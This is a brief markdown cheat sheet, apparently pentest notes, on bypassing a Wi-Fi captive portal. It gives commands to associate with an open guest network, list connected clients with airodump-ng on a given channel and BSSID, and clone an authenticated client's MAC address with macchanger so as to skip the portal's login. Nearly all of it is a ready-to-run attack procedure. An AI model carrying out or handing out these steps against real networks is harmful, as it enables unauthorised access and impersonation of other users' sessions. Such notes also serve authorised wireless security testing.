# Captive Portal Bypass

### 1) Bring the association up and request an address

With configuration file:

```
sudo wpa_supplicant -B -i wlan2 -c guest-open.conf
```
```
sudo dhclient wlan2
```

Without configuration file:

```
sudo iw dev wlan2 connect Guest-WiFi
```

Check information on wlan2

```
ip addr show wlan2
```

### 2) Bypass portal by spoofing a MAC address

Check clients on a specific Wi-Fi pinned to a specific channel filtered to a specific BSSID

```
sudo airodump-ng -c 6 --bssid BSSID wlan0mon
```

Take the target interface down

```
sudo ip link set wlan2 down
```

Rewrite the address a card presents to the network

```
sudo macchanger -m TARGET_MAC_ADDRESS wlan2
```

Restart target interface

```
sudo ip link set wlan2 up
```



